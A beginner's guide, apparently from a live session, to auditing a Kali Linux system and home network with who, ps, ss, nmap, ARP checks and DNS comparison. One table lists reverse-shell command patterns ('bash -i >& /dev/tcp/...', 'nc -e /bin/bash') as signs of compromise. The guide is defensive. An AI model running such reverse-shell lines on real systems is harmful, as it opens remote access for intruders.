# 🛡️ How to Audit Your Linux System & Home Network for Unauthorised Access

> A step-by-step beginner-friendly guide to performing a full security audit on a Kali Linux system. You will learn how to detect unauthorised users, analyse running processes, inspect open ports, scan your local network, and check for Man-in-the-Middle attacks — using only built-in Linux tools and nmap.

**No prior experience required. Every command is explained.**

---

## 📋 Table of Contents

- [What You Will Learn](#what-you-will-learn)
- [What You Need](#what-you-need)
- [Phase 1 — Who Is Logged Into the System?](#phase-1--who-is-logged-into-the-system)
- [Phase 2 — What Processes Are Running?](#phase-2--what-processes-are-running)
- [Phase 3 — What Ports Are Open?](#phase-3--what-ports-are-open)
- [Phase 4 — Who Is on Your Network?](#phase-4--who-is-on-your-network)
- [Phase 5 — Is Anyone Intercepting Your Traffic? (MITM)](#phase-5--is-anyone-intercepting-your-traffic-mitm)
- [Phase 6 — Is Your DNS Being Tampered With?](#phase-6--is-your-dns-being-tampered-with)
- [How to Read Your Results](#how-to-read-your-results)
- [Common Mistakes & Gotchas](#common-mistakes--gotchas)
- [Tools Reference](#tools-reference)
- [What to Do If You Find Something Suspicious](#what-to-do-if-you-find-something-suspicious)

---

## What You Will Learn

By the end of this guide you will be able to answer all of the following questions about any Linux system:

- Is anyone else logged into my machine right now?
- Are there any suspicious processes running?
- Does my system have unexpected ports open?
- Are there unknown devices on my network?
- Is someone performing a Man-in-the-Middle attack on me?
- Is my DNS being hijacked?

These are the first questions any security professional asks when investigating a potentially compromised system.

---

## What You Need

- A machine running **Kali Linux** (or any Debian-based Linux)
- A terminal
- `sudo` / root access
- `nmap` installed (`sudo apt install nmap`)

> **Note:** Most commands in this guide work on any Linux distribution, not just Kali.

---

## Phase 1 — Who Is Logged Into the System?

The first thing to check in any security audit is: **who is currently on this machine?**

### Step 1.1 — Basic user check with `who`

```bash
who
```

**What this does:** Lists every user currently logged in, which terminal they are on, when they logged in, and where they logged in from.

**Example output:**
```
[username]    pts/0    -    23:17    0.00s w
```

**How to read it:**

| Column | Meaning |
|--------|---------|
| `[username]` | The logged-in username |
| `pts/0` | Virtual terminal — SSH or terminal emulator session |
| `tty1`–`tty6` | Physical local login at the machine |
| `23:17` | Time they logged in |
| IP in brackets | If present, the IP they connected from (remote login) |

> 🚩 **Red flag:** An IP address you don't recognise in the last column means someone logged in remotely from an unknown location.

---

### Step 1.2 — Extended check with `w`

```bash
w
```

**What this does:** Same as `who` but also shows what command each user is currently running and how long they have been idle.

**Example output:**
```
 00:05:01 up 1 day, 1:05, 1 user, load average: 0.82, 0.74, 0.61
USER     TTY   FROM   LOGIN@  IDLE  WHAT
[username] pts/0  -    23:17  0.00s  w
```

**Key columns to focus on:**

| Column | What to look for |
|--------|-----------------|
| `IDLE` | `0.00s` means actively typing right now |
| `WHAT` | The command they are running — suspicious if you see `bash -i`, `nc`, `python3 -c` |
| Load average | Three numbers — if all are high and you are not doing anything, someone else might be |

---

### Step 1.3 — Check authentication logs

On modern Kali Linux, `/var/log/auth.log` does not exist. Use `journalctl` instead:

```bash
sudo journalctl _FACILITY=10 -n 50
```

**What this does:** Shows the last 50 authentication events — logins, sudo usage, SSH connections, and PAM events. `_FACILITY=10` is the syslog code for the auth system.

**To check specifically for SSH login attempts:**
```bash
sudo journalctl -u ssh | grep "Accepted\|Failed"
```

**What to look for:**
- `Accepted password for` = someone successfully logged in via SSH
- `Failed password for` = failed login attempt
- Many `Failed` entries in a row = someone is brute-forcing your SSH

**Example of a normal (harmless) log entry:**
```
May 29 23:25:01 kali CRON[915193]: pam_unix(cron:session): session opened
                                    for user root(uid=0) by root(uid=0)
```
This is just a scheduled cron job — completely normal. Cron jobs fire at regular intervals (`:00`, `:25`, `:55`) and always appear in auth logs.

---

## Phase 2 — What Processes Are Running?

Even if no extra users show up in `who`, a compromised system can have **hidden processes** running in the background. This phase teaches you to spot them.

### Step 2.1 — List all processes with `ps aux`

```bash
ps aux
```

**What this does:** Lists every single running process on the system with its owner, CPU usage, memory usage, and the full command.

**Breaking down the columns:**

```
USER       PID  %CPU  %MEM   VSZ    RSS   TTY   STAT  START   TIME  COMMAND
[username] 5374  25.9   2.2  12482  7407    ?    Sl   May28  422:40  firefox-esr
```

| Column | Meaning |
|--------|---------|
| `USER` | Who owns/started this process |
| `PID` | Process ID — unique number for this process |
| `%CPU` | How much CPU it is using right now |
| `%MEM` | How much RAM it is using |
| `STAT` | Process state (see below) |
| `START` | When it started |
| `TIME` | Total CPU time consumed (not wall time) |
| `COMMAND` | The actual program being run |

**STAT codes explained:**

| Code | Meaning |
|------|---------|
| `S` | Sleeping — waiting for something, using no CPU |
| `R` | Running — actively using CPU |
| `I` | Idle kernel thread |
| `Z` | Zombie — finished but not cleaned up yet (harmless) |
| `s` | Session leader |
| `l` | Multi-threaded |
| `+` | In the foreground |

---

### Step 2.2 — See the process tree with `ps auxf`

```bash
ps auxf
```

The `f` flag adds a **tree view** showing which process launched which. This is much more powerful because it reveals the full chain of execution.

**Example tree:**
```
lightdm
└── xfce4-session
    ├── xfwm4
    ├── xfce4-panel
    │   ├── firefox-esr (PID 5374)
    │   │   └── 14x content renderer processes
    │   ├── spotify (PID 906827)
    │   │   └── renderer (50% CPU — actively playing music)
    │   └── claude-desktop
    │       └── electron processes
    └── Thunar, xfdesktop, nm-applet...
```

**Why this matters:** A reverse shell or backdoor will often appear as an unexpected child of a suspicious parent — for example, `bash` as a child of `python3`, or `nc` (netcat) running with no obvious parent.

---

### Step 2.3 — What to look for

**Normal processes you will always see:**
- Kernel threads in `[square brackets]` — these are part of Linux itself
- `systemd`, `dbus`, `NetworkManager`, `lightdm` — system services
- Your desktop environment (`xfce4`, `gnome`, etc.)
- Your own apps (browser, terminal, etc.)

**Suspicious signs:**

| What you see | Why it's suspicious |
|---|---|
| `bash -i >& /dev/tcp/x.x.x.x/4444` | Classic reverse shell |
| `nc -e /bin/bash` | Netcat backdoor |
| `python3 -c 'import socket...'` | Python reverse shell |
| Unknown process owned by `root` | Privilege escalation |
| High CPU from a process you didn't start | Possible crypto miner |
| `<defunct>` zombie with suspicious parent | May indicate crashed malware |

**Real example from this audit — normal high CPU explained:**
```
USER       PID   %CPU  COMMAND
[username] 906951  50.2  /usr/share/spotify/spotify --type=renderer
```
This looks alarming at 50% CPU, but the `--type=renderer` flag tells you it is Spotify's display process actively rendering the UI while music plays. **Context matters.**

---

### Step 2.4 — How many processes is normal?

A typical desktop Linux system running a browser and media player will have **120–180 processes**. This sounds like a lot but most are idle kernel threads using 0% CPU. Only 5–6 are ever doing real work at any moment.

---

## Phase 3 — What Ports Are Open?

An open port is a door into your system. This phase teaches you to check what doors exist and whether they should be there.

### Step 3.1 — List all listening ports with `ss`

```bash
ss -tulnp
```

**Flags explained:**

| Flag | Meaning |
|------|---------|
| `-t` | Show TCP connections |
| `-u` | Show UDP connections |
| `-l` | Show only listening (open) ports |
| `-n` | Show numbers, not service names |
| `-p` | Show which process owns each port |

**Example output:**
```
Netid  State   Local Address:Port   Process
udp    UNCONN  0.0.0.0:57621        spotify (Spotify Connect)
udp    UNCONN  0.0.0.0:1900         spotify (SSDP/UPnP discovery)
udp    UNCONN  0.0.0.0:5353         spotify, firefox, kdeconnectd (mDNS)
udp    UNCONN  *:1716               kdeconnectd (KDE Connect main port)
tcp    LISTEN  0.0.0.0:57621        spotify (Spotify Connect TCP)
tcp    LISTEN  0.0.0.0:60729        spotify (local IPC)
tcp    LISTEN  *:1716               kdeconnectd
```

**How to read the address column:**

| Address | Meaning |
|---------|---------|
| `0.0.0.0:PORT` | Listening on all IPv4 interfaces — accessible from your network |
| `127.0.0.1:PORT` | Localhost only — only your machine can reach it |
| `*:PORT` | Listening on all interfaces (IPv4 + IPv6) |

---

### Step 3.2 — What ports are normal vs suspicious

**Common legitimate ports:**

| Port | Service | Normal? |
|------|---------|---------|
| `5353` | mDNS (device discovery) | ✅ Yes |
| `1716` | KDE Connect | ✅ If you use it |
| `57621` | Spotify Connect | ✅ If Spotify is open |
| `631` | CUPS printer | ✅ Yes |
| `22` | SSH | ⚠️ Only if you need remote access |

**Ports that should make you investigate:**

| Port | Associated with |
|------|----------------|
| `4444` | Metasploit default listener |
| `1337` | Common hacker/C2 port |
| `6667` | IRC (used by older botnets) |
| `31337` | Classic backdoor port |
| Any high port with no known process | Investigate immediately |

> 🚩 **Red flag:** A listening port with no process name shown (empty `Process` column) — this can indicate a rootkit hiding the owning process.

---

### Step 3.3 — Check active connections (not just listeners)

```bash
ss -tnp state established
```

**What this does:** Shows only currently active connections — sessions happening right now, not just ports waiting for connections.

> 🚩 **Red flag:** An outbound connection to an unknown IP on a port like 4444, 1337, or 443 from a process like `bash` or `python3`.

---

## Phase 4 — Who Is on Your Network?

Even if your machine is clean, someone else on your network can intercept your traffic. First, find every device on your LAN.

### Step 4.1 — Find your subnet

Before scanning, you need to know your own IP address and subnet:

```bash
ip addr show
```

Look for your active interface (usually `wlan0` for WiFi or `eth0` for ethernet):
```
3: wlan0: <BROADCAST,MULTICAST,UP,LOWER_UP>
    inet 10.x.x.xxx/24
```

The `/24` means your subnet covers `x.x.x.1` to `x.x.x.254`. That is the range you will scan.

---

### Step 4.2 — Ping sweep with nmap

```bash
sudo nmap -sn 10.x.x.xxx/24
```

**What this does:** Sends a ping to every IP in the range and reports which ones respond. The `-sn` flag means "no port scan" — just discover who is alive. Fast and minimally intrusive.

**Example output:**
```
Nmap scan report for 10.x.x.xxx
Host is up (0.0064s latency).
MAC Address: 98:9D:5D:XX:XX:XX (Vantiva USA)

Nmap scan report for 10.x.x.xxx
Host is up (0.018s latency).
MAC Address: 84:69:93:XX:XX:XX (HP)
```

**What nmap tells you from the MAC address:**
- The first 3 bytes of a MAC address identify the manufacturer (OUI)
- nmap looks this up automatically and shows you the vendor name
- This lets you identify devices without scanning them further

---

### Step 4.3 — Identify unknown devices

Some devices will show `Unknown` as their vendor. This is **not automatically suspicious** — it usually means the device is using **MAC address randomization**, a privacy feature built into all modern smartphones (Android 10+, iOS 14+, Windows 11).

**How to tell a randomized MAC:**
The second hex digit of a randomized MAC is always `2`, `6`, `A`, or `E`:
```
AE:DD:D9:XX:XX:XX  ← 'E' in second position = randomized = phone/tablet
8A:1E:08:XX:XX:XX  ← 'A' in second position = randomized = phone/tablet
```

**To get the OS of an unknown device:**
```bash
sudo nmap -O 10.x.x.xxx
```

**Example result that confirms an iPhone:**
```
PORT      STATE SERVICE
62078/tcp open  iphone-sync
Device type: phone
Running: Apple iOS 15.X
```

Port `62078` is Apple's iTunes/Finder sync port — it only appears on Apple devices, making it a reliable fingerprint.

---

### Step 4.4 — Identify devices using TTL

If OS detection doesn't work (device has no open ports), use `ping` and read the TTL value:

```bash
ping -c 2 10.x.x.xxx
```

```
64 bytes from 10.x.x.xxx: icmp_seq=1 ttl=64
```

| TTL value | Likely OS |
|-----------|-----------|
| `64` | Linux, Android, or iOS |
| `128` | Windows |
| `255` | Router or network equipment |

---

### Step 4.5 — Practical tip: identify unknown home devices

If you are on a home network and cannot identify a device technically, the fastest method is to temporarily block it from the router's admin panel (`http://your-router-ip`) one device at a time and ask household members who lost their connection. This is more reliable than technical fingerprinting for identifying family members' devices.

---

## Phase 5 — Is Anyone Intercepting Your Traffic? (MITM)

A **Man-in-the-Middle (MITM) attack** is when an attacker positions themselves between you and your router to silently read or modify your traffic. The most common technique is **ARP spoofing**.

### How ARP spoofing works

Every device on a network has an IP address and a MAC address. ARP is the protocol that maps IPs to MACs. In an ARP spoofing attack:

```
Normal:   Your PC → Router (real MAC) → Internet
Attacked: Your PC → Attacker (fake MAC) → Router → Internet
                     ↑ reads everything here
```

The attacker sends fake ARP replies to your machine claiming their MAC address belongs to the router's IP. Your machine believes them and sends all traffic to the attacker instead.

---

### Step 5.1 — Check your ARP table

```bash
arp -a
```

**Example output:**
```
? (10.x.x.xxx) at XX:XX:XX:XX:XX:XX [ether] on wlan0   ← router
? (10.x.x.xxx) at XX:XX:XX:XX:XX:XX [ether] on wlan0   ← device 1
? (10.x.x.xxx) at XX:XX:XX:XX:XX:XX [ether] on wlan0   ← device 2
```

**The critical check — look for duplicate MACs:**

> 🚩 **Red flag:** If two different IP addresses show the **same MAC address**, ARP spoofing is occurring. The attacker has injected their MAC as both their own IP and your router's IP.

```bash
# This command makes it easy to spot duplicates
arp -a | awk '{print $4}' | sort | uniq -d
```

If this returns any output — you have duplicate MACs and a potential MITM attack.

---

### Step 5.2 — Verify your router's MAC hasn't changed

During the network scan (Phase 4), nmap told you your router's MAC address. Compare it to what the ARP table shows:

```bash
arp -a | grep <your-router-ip>
```

The MAC shown here should exactly match what nmap reported. If it is different, someone has poisoned your ARP cache.

---

### Step 5.3 — Verify your default gateway

```bash
ip route | grep default
```

**Expected output:**
```
default via 10.x.x.xxx dev wlan0 proto dhcp metric 600
```

The IP after `via` should be your router's IP. If it points to a different IP — your routing has been tampered with.

---

## Phase 6 — Is Your DNS Being Tampered With?

**DNS (Domain Name System)** translates human-readable names like `google.com` into IP addresses. If an attacker controls your DNS, they can silently redirect you to fake websites even when you type the correct address.

### Step 6.1 — Find your DNS server

```bash
resolvectl status | grep "DNS Servers"
# or if resolvectl is not available:
cat /etc/resolv.conf
```

Your DNS server should be one of:
- Your router's IP (most common at home)
- A known public DNS like `8.8.8.8` (Google) or `1.1.1.1` (Cloudflare)
- Your ISP's DNS server

> 🚩 **Red flag:** An unfamiliar IP that is not your router and not a known public DNS.

---

### Step 6.2 — The DNS comparison test

This is the most powerful DNS check. You query the same domain from two different DNS servers and compare the results. If someone is tampering with your DNS, the results will differ.

```bash
# Ask Google's public DNS directly (bypasses your local DNS entirely)
dig google.com @8.8.8.8

# Ask your local/ISP DNS (the one your system normally uses)
dig google.com
```

**What to look for in the output:**
```
;; ANSWER SECTION:
google.com.   277   IN   A   XXX.XXX.XXX.XXX   ← the IP address returned
```

**The test:** Both commands should return the **exact same IP address** for `google.com`.

| Result | Meaning |
|--------|---------|
| Both return the same IP | ✅ DNS is clean |
| Different IPs returned | 🚩 DNS may be hijacked |

---

### Step 6.3 — Verify your ISP's DNS server is legitimate

If your DNS server is an unfamiliar IP, look it up:

```bash
whois <dns-server-ip> | grep -E "OrgName|netname|descr"
```

It should belong to your ISP or a known DNS provider. If it belongs to an unknown organisation — investigate further.

---

## How to Read Your Results

### Quick reference — normal vs suspicious

| Finding | Normal | Suspicious |
|---------|--------|------------|
| 1 user in `who` | ✅ | Multiple unknown users |
| 120–180 processes | ✅ | Unexpected `bash`/`nc` as root |
| Ports owned by known apps | ✅ | Open port with no process name |
| All MACs unique in ARP | ✅ | Duplicate MACs |
| DNS returns same IP from both servers | ✅ | Different IPs from different servers |
| Gateway = router IP | ✅ | Gateway = unknown IP |
| Cron firing at regular intervals | ✅ | Cron jobs you didn't create |

### Real audit results (from this guide's live session)

```
Active users on system    ✅  One user only
SSH login attempts        ✅  None detected
Running processes         ✅  152 total, all identified
Listening ports           ✅  Only Spotify + KDE Connect
LAN devices               ✅  8 devices, all accounted for
ARP table integrity       ✅  No duplicate MACs
Default gateway           ✅  Points to real router
DNS responses             ✅  Identical from both servers
DNS server ownership      ✅  Confirmed ISP (legitimate)
Intrusion prevention      ✅  fail2ban active
```

---

## Common Mistakes & Gotchas

**"I can't find `/var/log/auth.log`"**
Modern Kali and Debian systems use `systemd-journald` instead of syslog. Use `journalctl` — the auth log file simply does not exist by default.

**"nmap shows `Unknown` vendor for some devices"**
Not suspicious. Modern phones use MAC randomization. Check for the randomized MAC pattern (second hex digit `2`, `6`, `A`, `E`) and scan for port `62078` to identify Apple devices.

**"I have 150+ processes, is that normal?"**
Yes. About 60 of those are kernel threads in `[square brackets]` doing nothing. The real count of active processes is much lower.

**"A cron job appears in my auth log"**
Normal. Cron fires regularly and always logs to auth. Look at the time — if it fires at clean intervals (`:00`, `:15`, `:25`, `:55`) it is a system task.

**"Spotify/Firefox is using 50% CPU"**
Check what the process is doing. `--type=renderer` means it is drawing the UI. High CPU from a renderer while actively using the app is expected. High CPU from a renderer while the app is minimised and paused is worth investigating.

**"`ps auxf` shows `300%` CPU briefly"**
`ps` itself can spike briefly when scanning all processes across multiple CPU cores. Disappears immediately. Not a concern.

---

## Tools Reference

| Tool | Install | Purpose |
|------|---------|---------|
| `who` | Built-in | Show logged-in users |
| `w` | Built-in | Users + what they are running |
| `ps` | Built-in | Process list |
| `ss` | Built-in | Socket/port statistics |
| `arp` | Built-in | ARP table (MITM detection) |
| `ip` | Built-in | Network interfaces and routing |
| `ping` | Built-in | Connectivity + TTL OS hinting |
| `journalctl` | Built-in (systemd) | Auth and system logs |
| `dig` | `apt install dnsutils` | DNS queries |
| `nmap` | `apt install nmap` | Network scanning + OS detection |
| `whois` | `apt install whois` | IP ownership lookup |
| `fail2ban` | `apt install fail2ban` | Intrusion prevention (brute force) |

---

## What to Do If You Find Something Suspicious

**Suspicious process running:**
```bash
# Get more info about the process
ls -la /proc/<PID>/exe      # what binary is it?
cat /proc/<PID>/cmdline     # full command line
lsof -p <PID>               # what files/sockets does it have open?

# Kill it if confirmed malicious
sudo kill -9 <PID>
```

**Unknown device on network:**
```bash
# Deep scan the device
sudo nmap -A 10.x.x.xxx

# Block it via your router's admin panel
# http://<router-ip>  → Connected Devices → Block
```

**Duplicate MACs (ARP spoofing detected):**
```bash
# Identify which IP has the fake MAC
arp -a

# Immediately disconnect from the network
sudo ip link set wlan0 down

# Change to a trusted network or use a VPN
```

**DNS hijacking detected:**
```bash
# Manually set a trusted DNS server
echo "nameserver 1.1.1.1" | sudo tee /etc/resolv.conf

# Or configure it permanently via NetworkManager
sudo nmcli con mod <connection-name> ipv4.dns "1.1.1.1 8.8.8.8"
```

---

## Next Steps to Improve Your Security

- [ ] Install `arpwatch` to continuously monitor for ARP changes
- [ ] Configure `fail2ban` to block SSH brute force attempts
- [ ] Run `lynis` for a full system hardening audit (`sudo apt install lynis && sudo lynis audit system`)
- [ ] Set up automated weekly network scans with logging
- [ ] Configure DNS-over-HTTPS (DoH) to encrypt DNS queries
- [ ] Disable SSH password authentication and use key-based auth only
- [ ] Review and harden `/etc/crontab` and `/etc/cron.d/`

---

*Written from a live security audit session | Platform: Kali Linux | May 2026*

> **Disclaimer:** Only perform network scans on networks you own or have explicit permission to test. Unauthorised scanning may be illegal in your jurisdiction.
